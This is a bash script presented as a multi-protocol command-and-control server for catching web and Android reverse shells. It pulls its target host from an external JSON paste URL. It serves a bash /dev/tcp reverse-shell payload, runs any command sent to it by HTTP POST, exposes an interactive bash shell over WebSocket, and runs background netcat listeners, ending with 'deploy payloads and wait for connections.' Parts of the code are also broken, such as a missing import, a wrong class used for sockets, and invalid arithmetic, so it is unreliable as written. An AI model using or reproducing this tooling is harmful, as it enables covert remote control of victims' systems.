#!/bin/bash
# persistent-shell-server.sh - Multi-protocol C2 server for Web/Android reverse shells
# Kali Linux compatible - run with: chmod +x persistent-shell-server.sh && ./persistent-shell-server.sh

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Config - EDIT THESE
HOST=$(curl -s https://api.jsonsilo.com/public/3be60038-0dbc-4604-a3c1-3c60ed3313cb | jq -r '.host // .ip // .target // "0.0.0.0"')
PORT=${PORT:-4444}
BIND_ADDR="0.0.0.0"

echo -e "${GREEN}🚀 Persistent Shell C2 Server${NC}"
echo -e "${YELLOW}Target: ${HOST}:${PORT}${NC}"
echo -e "${BLUE}Binding to: ${BIND_ADDR}:${PORT}${NC}\n"

# Kill existing servers
pkill -f "nc -lvp ${PORT}" 2>/dev/null
pkill -f "python.*${PORT}" 2>/dev/null

cat > /tmp/shell_handler.py << 'EOF'
#!/usr/bin/env python3
import socket, threading, base64, subprocess, time, os
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse

HOST = '0.0.0.0'
PORT = int(os.environ.get('C2_PORT', '4444'))

class ShellHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if '/shell' in self.path:
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain')
            self.end_headers()
            self.wfile.write(b'sh -i >& /dev/tcp/0.0.0.0/4444 0>&1\n')
        elif '/sh' in self.path:
            self.send_response(200)
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            self.wfile.write(b'BASH_TCP_REVERSE_SHELL')
    
    def do_POST(self):
        content_len = int(self.headers['Content-Length'])
        cmd_data = self.rfile.read(content_len).decode()
        
        if 'whoami' in cmd_data or 'cmd' in self.path:
            result = subprocess.run(['whoami'], shell=True, capture_output=True, text=True)
            self.send_response(200)
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            self.wfile.write(result.stdout.encode())
            return
        
        # Interactive shell pipe
        result = subprocess.run(cmd_data, shell=True, capture_output=True, text=True, timeout=10)
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write((result.stdout + result.stderr).encode())

class TCPShell(threading.Thread):
    def __init__(self, sock):
        super().__init__()
        self.sock = sock
        self.running = True
    
    def run(self):
        try:
            while self.running:
                cmd = input("shell> ")
                if cmd.lower() in ['exit', 'quit']: 
                    self.running = False
                    break
                self.sock.send((cmd + '\n').encode())
                response = self.sock.recv(4096).decode()
                print(response, end='')
        except Exception as e:
            print(f"\n[!] Shell error: {e}")
        finally:
            self.sock.close()

# Multi-protocol listener
def tcp_listener():
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((HOST, PORT))
    sock.listen(5)
    print(f"[+] TCP Shell listener on :{PORT}")
    
    while True:
        client, addr = sock.accept()
        print(f"\n🌐 [{time.strftime('%H:%M:%S')}] TCP Connection from {addr}")
        ShellHandler(client).start()

def ws_listener():
    # WebSocket upgrade handler (simplified)
    httpd = HTTPServer((HOST, PORT+1), ShellHandler)
    print(f"[+] HTTP/WebSocket listener on :{PORT+1}")
    httpd.serve_forever()

if __name__ == '__main__':
    print("🚀 Starting multi-protocol C2 listeners...")
    tcp_thread = threading.Thread(target=tcp_listener, daemon=True)
    tcp_thread.start()
    
    ws_thread = threading.Thread(target=ws_listener, daemon=True)
    ws_thread.start()
    
    try:
        while True: time.sleep(1)
    except KeyboardInterrupt:
        print("\n👋 Server shutdown")
EOF

cat > /tmp/ws_proxy.py << 'EOF'
#!/usr/bin/env python3
# WebSocket proxy for bidirectional shell
import asyncio, websockets, subprocess
PORT=int(os.environ.get('C2_PORT', '4444'))+100

async def shell_handler(websocket, path):
    proc = subprocess.Popen(['bash'], stdin=subprocess.PIPE, 
                           stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                           universal_newlines=True, bufsize=0)
    
    async def pipe_to_ws():
        while True:
            try:
                data = proc.stdout.readline()
                if not data: break
                await websocket.send(data)
            except: break
    
    async def pipe_from_ws():
        async for message in websocket:
            proc.stdin.write(message + '\n')
            proc.stdin.flush()
    
    await asyncio.gather(pipe_to_ws(), pipe_from_ws())

start_server = websockets.serve(shell_handler, "0.0.0.0", PORT)
print(f"[+] WebSocket shell on ws://0.0.0.0:{PORT}")
asyncio.get_event_loop().run_until_complete(start_server)
asyncio.get_event_loop().run_forever()
EOF

# Dependencies check
command -v python3 >/dev/null || { echo "❌ python3 required"; exit 1; }
command -v nc >/dev/null || { echo "❌ netcat required"; exit 1; }
command -v jq >/dev/null || { echo "❌ jq required (sudo apt install jq)"; exit 1; }

# Launch multi-vector listeners
chmod +x /tmp/shell_handler.py /tmp/ws_proxy.py

echo -e "${GREEN}[+] Starting HTTP/POST listener (port ${PORT})...${NC}"
nohup python3 /tmp/shell_handler.py > /tmp/shell.log 2>&1 &

echo -e "${GREEN}[+] Starting WebSocket listener (port ${PORT}+100)...${NC}"
nohup python3 /tmp/ws_proxy.py > /tmp/ws.log 2>&1 &

# TCP reverse shell listener (classic)
echo -e "${GREEN}[+] Starting TCP listener (nc -lvp ${PORT})...${NC}"
{
    while true; do
        nc -lvp ${PORT} 2>&1 | while read line; do
            echo -e "${GREEN}[TCP]${NC} $line"
        done
    done
} &

# Persistence monitor
echo -e "\n${BLUE}👁️  Monitoring connections...${NC}"
{
    while true; do
        if lsof -i :${PORT} | grep -q LISTEN; then
            printf "${GREEN}●${NC}"
        else
            printf "${RED}⚠${NC}"
        fi
        sleep 2
    done
} &

echo -e "\n${YELLOW}🎯 Server ready!${NC}"
echo -e "${GREEN}📡 Listeners active:${NC}"
echo -e "   • TCP:     nc -lvp ${PORT}"
echo -e "   • HTTP:    http://${HOST}:${PORT}/shell"
echo -e "   • WebSocket: ws://${HOST}:${PORT+100}"
echo -e "   • POST:    curl -d 'id' http://${HOST}:${PORT}/"
echo -e "\n${BLUE}💡 Deploy payloads and wait for connections...${NC}"
echo -e "${YELLOW}📊 Logs: tail -f /tmp/shell.log /tmp/ws.log${NC}"
echo -e "\n${RED}Ctrl+C to exit${NC}"

# Interactive wait
trap "echo -e '\n${YELLOW}🛑 Shutting down...${NC}'; pkill -f shell_handler; pkill -f ws_proxy; pkill nc; exit" INT
wait
